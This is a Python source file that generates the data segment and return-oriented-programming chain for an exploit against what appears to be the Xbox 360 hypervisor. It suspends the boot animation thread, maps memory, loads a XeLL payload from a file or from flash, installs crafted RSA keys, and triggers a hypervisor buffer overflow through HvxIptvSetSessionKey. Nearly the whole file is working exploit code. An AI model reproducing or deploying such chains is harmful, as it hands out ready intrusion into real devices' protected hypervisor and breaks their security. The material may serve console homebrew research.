"""Generate the data segment and ROP chain shared by the exploit targets."""

import base64
import struct

from gadgets import *
import rsa

ATTU_IMAGE_SIZE = 0x171000
XELL_ADDRESS = rsa.XELL_ADDRESS

# Fixed physical layout used by the chain (VA = PHYS_WINDOW + PA).
PHYS_WINDOW = 0xA0000000
TEMP_PHYS = 0x04010000
TEMP_VA = PHYS_WINDOW + TEMP_PHYS
XELL_VA = PHYS_WINDOW + XELL_ADDRESS
# Boot animation thread pointer (AnipBootAnimThread).
ANIP_BOOTANIM_THREAD = 0x8017CDC0
KEY_SLOT = 0x390  # sizeof(XECRYPT_RSAPRV_2048)
AV_KEY = 0x103
AUTH_KEY = 0x104
PAGE_LARGE_PROTECT = 0x2000_0004  # MEM_LARGE_PAGES | PAGE_READWRITE
XELL_PATH = b"\\Device\\Mass0\\xell-2f.bin"

# Physical flash is at FLASH_CPU_BASE + its NAND offset.  Both early-boot
# loaders share the kernel's single 64 KB PCI mapping window.
FLASH_CPU_BASE = 0xC8000000
MM_PCI_SPACE_MAPPING_BASE = 0x7FED0000

# IPTV hypervisor image info.
ATTU_HV_IMAGE_INFO = base64.b64decode(
    "MbnGeTWhDVOMdPppRGwI04uh3GilbreZT0My0AHNm9xVvTQKy1dyiIO+jDFe+BcUwn/Xh3ze0fSxMFCP"
    "LUi4dXRtz4m38bicDGZ9bk3/zIUB6eGZXTbhuPSUGhYFV1ft7P06YzQuwZnj2l85Z1Wy89aKyg5DAaN5"
    "iyBTITip6bvEhxbrM1uANVzHTspb9uPovsSbFwVaUzZdNZjkHQUhZLaX5N4X0AHVLgJHoHIt0QzFYEt9"
    "uOQbJQTzQ4cMuHAVo4LKDrSdhzj9w3gW9gzV9iwkq3w2VxxdKznul7qHplUAbZiaTY2PEBUgDWVMBJXx"
    "GfNsgEBQw0V4blT0jFxCSAAAAXQQAQAAkgAAAHpP7EBGmIcrv1KCEOaHHAcoJ8l5AAAAAzbdQo/6LPAA"
    "/Qul8+CYFAq3bTWJAAAAAAAAAAAAAAAAAAAAACeD8ZoWFdZJyFOt1ADn9qkAAAAArfwUJl4TL71sZtox"
    "Uac+HRXNyiL/////"
)

BLOB_SIZES = {
    "iptv_hv_image_info": len(ATTU_HV_IMAGE_INFO),
    "iptv_priv_key": len(rsa.PRIV_KEY),
    "iptv_controlled_input": len(rsa.CONTROLLED_INPUT),
}


def build_data_segment(base, file_path=XELL_PATH, with_game_region=False):
    out = bytearray()
    A = {}

    def align(n):  # 2^n byte boundary
        nonlocal out
        out += b"\x00" * ((2**n - (len(out) % 2**n)) % 2**n)

    def dw(v=0):
        nonlocal out
        out += struct.pack(">I", v & 0xFFFFFFFF)

    def rec(name):
        A[name] = base + len(out)

    rec("_xell_file_path")
    out += file_path
    out += b"\x00"
    align(4)

    rec("_iptv_hv_image_info")
    out += ATTU_HV_IMAGE_INFO
    rec("_iptv_priv_key")
    out += rsa.PRIV_KEY
    rec("_iptv_controlled_input")
    out += rsa.CONTROLLED_INPUT

    # Runtime output for the CPU-0 migration.
    rec("_old_affinity")
    dw(0)

    if with_game_region:
        # SECURED_DATA.GAME_REGION, big-endian and region 1.  It cannot be
        # addressed physically in this stack-resident copy, so the chain
        # copies it to TEMP_PHYS before calling HvxKeysSetKey.
        rec("_game_region")
        out += struct.pack(">H", 1)
        align(3)

    A["_data_segment_end"] = base + len(out)
    return bytes(out), A


class Builder:
    def __init__(self):
        self.words = []  # 32-bit words

    def add(self, *ws):
        for w in ws:
            self.words.append(w & 0xFFFFFFFF)

    def fill(self, n):
        self.words += [0] * (n // 4)

    def to_bytes(self):
        return b"".join(struct.pack(">I", w) for w in self.words)


def build_chain_words(DATA, xell_flash=None):
    b = Builder()

    if xell_flash is None:
        # Suspend the boot animation thread.
        g_rest31(b, ANIP_BOOTANIM_THREAD - LWZ_DISP, GADGETS["mr_r3_r31"])
        g_mr_r3_r31(b, GADGETS["lwz_r3"], GADGETS["cf_dispatch"])
        g_cf_dispatch(b, FUNCS["KeSuspendThread"], GADGETS["cf_dispatch"])

    # Move this thread to hardware thread 0.
    # Preload KeSetAffinityThread's r4/r5 and call GetCurrentThreadR11 through
    # cf_preload_r5_r4_r3_exit_r11; its clean rest29 tail then returns through
    # cf_dispatch to MrR3R11 with r4/r5 preserved.
    g_rest31(b, GADGETS["GetCurrentThreadR11"], GADGETS["mr_r11_r31"])
    g_mr_r11_r31(
        b,
        0x3030303030303030,
        0x3131313131313131,
        GADGETS["rest29"],
    )
    g_rest29(
        b,
        1 << 0,
        DATA["old_affinity"],
        0x3131313131313131,
        GADGETS["cf_preload_r5_r4_r3_exit_r11"],
    )
    # R11 := CurrentThread, then R3 := R11
    g_rest29(
        b,
        0x3030303030303030,
        0x3030303030303030,
        GADGETS["MrR3R11"],
        GADGETS["cf_dispatch"],
    )
    # KeSetAffinityThread(thread, 1, &old_affinity)
    g_cf_dispatch(b, FUNCS["KeSetAffinityThread"], GADGETS["cf_dispatch"])

    # Allocate the temp page.
    m_call_func(
        b,
        FUNCS["MmAllocatePhysicalMemoryEx"],
        r3=1,
        r4=0x10000,
        r5=PAGE_LARGE_PROTECT,
        r6=TEMP_PHYS,
        r7=TEMP_PHYS + 0x10000,
        r8=0x1000,
    )

    # Allocate the xell page.
    m_call_func(
        b,
        FUNCS["MmAllocatePhysicalMemoryEx"],
        r3=1,
        r4=0x40000,
        r5=PAGE_LARGE_PROTECT,
        r6=XELL_ADDRESS,
        r7=XELL_ADDRESS + 0x40000,
        r8=0x1000,
    )

    if xell_flash is None:
        # Read xell-2f.bin into the xell page.
        m_call_func(
            b,
            FUNCS["XeKeysReadFile"],
            r3=DATA["xell_file_path"],
            r4=XELL_VA,
            r5=0x40000,
            r6=0,
            r7=0,
        )
    else:
        # XELL occupies four 64 KB chunks at a fixed flash address.  Each
        # mapping returns MM_PCI_SPACE_MAPPING_BASE because the chunks are
        # 64 KB aligned.
        for off in range(0, 0x40000, 0x10000):
            m_call_func(
                b,
                FUNCS["MmMapPCISpace"],
                r3=FLASH_CPU_BASE + xell_flash + off,
            )
            m_call_func(
                b,
                FUNCS["memcpy"],
                r3=XELL_VA + off,
                r4=MM_PCI_SPACE_MAPPING_BASE,
                r5=0x10000,
            )

    if xell_flash is not None:
        # The extended key vault and game region are not initialized yet at
        # the RTC trigger.  HvxKeysSetKey takes a physical source address,
        # so use the temporary page rather than this stack's unknown PA.
        m_call_func(b, FUNCS["XeKeysExCreateKeyVault"])
        m_call_func(
            b,
            FUNCS["memcpy"],
            r3=TEMP_VA,
            r4=DATA["game_region"],
            r5=2,
        )
        m_call_func(
            b,
            FUNCS["HvxKeysSetKey"],
            r3=0x1003,
            r4=TEMP_PHYS,
            r5=2,
        )

    # Copy HV image info.
    m_call_func(
        b,
        FUNCS["memcpy"],
        r3=TEMP_VA,
        r4=DATA["iptv_hv_image_info"],
        r5=BLOB_SIZES["iptv_hv_image_info"],
    )

    # Create the hypervisor image mapping.
    m_call_func(
        b,
        FUNCS["HvxCreateImageMapping"],
        r3=1,
        r4=TEMP_PHYS,
        r5=ATTU_IMAGE_SIZE,
        r6=ATTU_IMAGE_SIZE,
    )

    # Copy the crafted CRT key.
    m_call_func(
        b,
        FUNCS["memcpy"],
        r3=TEMP_VA,
        r4=DATA["iptv_priv_key"],
        r5=BLOB_SIZES["iptv_priv_key"],
    )

    # Set the AUTH and AV keyslots.
    m_call_func(
        b,
        FUNCS["HvxKeysExSetKey"],
        r3=AUTH_KEY,
        r4=TEMP_PHYS + KEY_SLOT,
        r5=KEY_SLOT,
    )
    m_call_func(
        b,
        FUNCS["HvxKeysExSetKey"],
        r3=AV_KEY,
        r4=TEMP_PHYS,
        r5=KEY_SLOT,
    )

    # Copy the controlled input.
    m_call_func(
        b,
        FUNCS["memcpy"],
        r3=TEMP_VA,
        r4=DATA["iptv_controlled_input"],
        r5=BLOB_SIZES["iptv_controlled_input"],
    )

    # Run the RSA decrypt (overflows the hypervisor buffer).
    m_call_func(
        b,
        FUNCS["HvxIptvSetSessionKey"],
        r3=0,
        r4=AV_KEY,
        r5=TEMP_PHYS,
        r6=BLOB_SIZES["iptv_controlled_input"],
    )

    m_dbg_break(b)
    return b


def build_data_and_chain(base, file_path=XELL_PATH, xell_flash=None):
    """Return the shared data segment and ROP chain for one target."""
    data_bytes, A = build_data_segment(
        base,
        file_path,
        with_game_region=xell_flash is not None,
    )
    names = [
        "xell_file_path",
        "iptv_hv_image_info",
        "iptv_priv_key",
        "iptv_controlled_input",
        "old_affinity",
    ]
    if xell_flash is not None:
        names.append("game_region")
    DATA = {name: A["_" + name] for name in names}
    b = build_chain_words(DATA, xell_flash=xell_flash)
    return data_bytes, b.to_bytes()
